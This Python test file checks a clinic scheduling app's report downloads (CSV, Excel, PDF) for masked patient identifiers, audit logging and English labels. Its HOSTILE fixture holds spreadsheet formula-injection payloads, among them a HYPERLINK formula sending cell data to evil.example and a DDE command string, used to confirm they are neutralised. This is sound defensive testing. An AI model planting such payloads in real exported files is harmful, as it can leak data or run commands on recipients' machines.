"""The report downloads, as a manager receives them (M4 exit criterion).

"Downloads open in Excel with identifiers masked; formula-injection test cases are
neutralised." Each file here is opened with the library a spreadsheet or a PDF
reader would use, not inspected as bytes, and every patient value in it is checked
against the full value it must not contain.
"""

from __future__ import annotations

import csv
import io

import openpyxl
import pypdf
import pytest
from fastapi.testclient import TestClient
from sqlalchemy import func, select
from sqlalchemy.ext.asyncio import AsyncSession

from src.audit.context import AuditContext
from src.audit.models import AccessLogEntry
from src.registry.models import Patient
from src.scheduling import booking
from src.scheduling.reporting import FORMULAS
from tests.integration.factories import DOCUMENT, PHONE, appointment, at, create_graph, scope_client

#: Cells a spreadsheet would run as formulas, each a real attack shape: a link that
#: sends data out, a DDE command, and a sum that hides in an "at" prefix.
HOSTILE = (
    '=HYPERLINK("http://evil.example/?d="&A1,"ver")',
    "+cmd|' /C calc'!A0",
    "-2+3",
    "@SUM(1,2)",
)


@pytest.fixture(autouse=True)
def _audited(staff_context: AuditContext) -> AuditContext:
    return staff_context


def _range() -> dict[str, str]:
    """Wide enough for the factories' anchor month and the events stamped now."""
    return {"start_date": "2020-01-01", "end_date": at(28, 23).date().isoformat()}


async def _hostile_clinic(session: AsyncSession, client: TestClient) -> None:
    """One appointment per hostile name, each cancelled with a hostile reason."""
    graph = await create_graph(session)
    patient = await session.get(Patient, graph.patient_id)
    assert patient is not None
    patient.given_names = HOSTILE[0]
    for day, text in enumerate(HOSTILE, start=3):
        row = appointment(graph, at(day, 9))
        session.add(row)
        await session.flush()
        await booking.cancel(session, clinic_id=graph.clinic_id, appointment_id=row.id, reason=text)
    await session.commit()
    scope_client(client, graph)


async def _audit_count(session: AsyncSession) -> int:
    return int(await session.scalar(select(func.count()).select_from(AccessLogEntry)) or 0)


async def test_the_list_as_csv_is_masked_and_neutralised(
    session: AsyncSession, client: TestClient
) -> None:
    await _hostile_clinic(session, client)
    response = client.get(
        "/review/reports/appointments/export",
        params={**_range(), "figure": "cancelled", "format": "csv"},
    )
    assert response.status_code == 200, response.text
    assert response.headers["content-type"].startswith("text/csv")
    text = response.content.decode("utf-8-sig")
    rows = list(csv.reader(io.StringIO(text), delimiter=";"))

    header, body = rows[0], rows[1:]
    assert len(body) == len(HOSTILE)
    assert DOCUMENT not in text and PHONE not in text and "ana.gomez@example.com" not in text
    assert all(row[header.index("Documento")].endswith(DOCUMENT[-4:]) for row in body)
    for row in body:
        for cell in row:
            assert not cell.startswith(("=", "+", "-", "@")), cell
    assert {row[header.index("Motivo")] for row in body} == {"'" + value for value in HOSTILE}


async def test_the_list_as_excel_is_masked_and_never_a_formula(
    session: AsyncSession, client: TestClient
) -> None:
    await _hostile_clinic(session, client)
    response = client.get(
        "/review/reports/appointments/export",
        params={**_range(), "figure": "cancelled", "format": "xlsx"},
    )
    assert response.status_code == 200, response.text
    sheet = openpyxl.load_workbook(io.BytesIO(response.content)).active
    assert sheet is not None

    values = [cell for row in sheet.iter_rows(min_row=2) for cell in row]
    assert len(list(sheet.iter_rows(min_row=2))) == len(HOSTILE)
    assert not any(cell.data_type == "f" for cell in values), "a cell was stored as a formula"
    hostile = [
        cell
        for cell in values
        if isinstance(cell.value, str) and cell.value.startswith(("=", "+", "-", "@"))
    ]
    # The name on every row and every reason, shown exactly as typed and kept as text.
    assert len(hostile) == 2 * len(HOSTILE)
    assert all(cell.quotePrefix for cell in hostile)
    assert {cell.value for cell in hostile} >= set(HOSTILE)
    flat = " ".join(str(cell.value) for cell in values)
    assert DOCUMENT not in flat and PHONE not in flat


async def test_the_summary_as_excel_and_pdf_prints_every_formula(
    session: AsyncSession, client: TestClient
) -> None:
    await _hostile_clinic(session, client)
    excel = client.get("/review/reports/summary/export", params={**_range(), "format": "xlsx"})
    assert excel.status_code == 200, excel.text
    book = openpyxl.load_workbook(io.BytesIO(excel.content))
    assert book.sheetnames == ["Resumen", "Médicos", "Puntualidad"]
    summary = [cell.value for row in book["Resumen"].iter_rows() for cell in row]
    assert ["Canceladas", len(HOSTILE)] == summary[
        summary.index("Canceladas") : summary.index("Canceladas") + 2
    ]
    for formula in FORMULAS.values():
        assert formula in summary

    pdf = client.get("/review/reports/summary/export", params={**_range(), "format": "pdf"})
    assert pdf.status_code == 200, pdf.text
    assert pdf.headers["content-type"] == "application/pdf"
    text = " ".join(page.extract_text() for page in pypdf.PdfReader(io.BytesIO(pdf.content)).pages)
    assert "Resumen de citas" in text
    assert f"Canceladas | {len(HOSTILE)}" in text
    for formula in FORMULAS.values():
        # The PDF wraps long lines; compare without the line breaks it added.
        assert formula in " ".join(text.split())


async def test_the_summary_in_english_has_no_spanish_labels(
    session: AsyncSession, client: TestClient
) -> None:
    """locale=en, which the dashboard sends in English mode, prints the file in English.

    The data cells (names, documents, codes) are language-neutral and untouched; only
    the fixed chrome -- sheet names, headers, figures, formulas -- turns English.
    """
    await _hostile_clinic(session, client)
    excel = client.get(
        "/review/reports/summary/export", params={**_range(), "format": "xlsx", "locale": "en"}
    )
    assert excel.status_code == 200, excel.text
    book = openpyxl.load_workbook(io.BytesIO(excel.content))
    assert book.sheetnames == ["Summary", "Doctors", "Punctuality"]
    summary = [cell.value for row in book["Summary"].iter_rows() for cell in row]
    assert "Cancelled" in summary and "Canceladas" not in summary
    assert "Indicator" in summary and "Indicador" not in summary
    assert "cancelled ÷ total scheduled × 100" in summary  # noqa: RUF001

    pdf = client.get(
        "/review/reports/summary/export", params={**_range(), "format": "pdf", "locale": "en"}
    )
    text = " ".join(page.extract_text() for page in pypdf.PdfReader(io.BytesIO(pdf.content)).pages)
    assert "Appointment summary" in text and "Resumen de citas" not in text


@pytest.mark.parametrize(
    ("path", "fmt"),
    [
        ("/review/reports/summary/export", "xlsx"),
        ("/review/reports/summary/export", "pdf"),
        ("/review/reports/appointments/export", "xlsx"),
        ("/review/reports/appointments/export", "csv"),
    ],
)
async def test_every_download_is_audit_logged(
    session: AsyncSession, client: TestClient, path: str, fmt: str
) -> None:
    """Rev3: "every report view and download is audit-logged". The entry names
    the file's view and format, so the log can say which download it was."""
    await _hostile_clinic(session, client)
    before = await _audit_count(session)
    response = client.get(path, params={**_range(), "format": fmt, "figure": "cancelled"})
    assert response.status_code == 200, response.text
    assert await _audit_count(session) > before
    view = path.removeprefix("/review/").removesuffix("/export").replace("reports/", "")
    logged = await session.scalar(
        select(func.count())
        .select_from(AccessLogEntry)
        .where(AccessLogEntry.resource == f"reports/{view}.{fmt}")
    )
    assert logged == 1


async def test_a_format_that_is_not_offered_is_refused(
    session: AsyncSession, client: TestClient
) -> None:
    await _hostile_clinic(session, client)
    assert client.get("/review/reports/summary/export", params={"format": "csv"}).status_code == 422
    assert (
        client.get("/review/reports/appointments/export", params={"format": "pdf"}).status_code
        == 422
    )
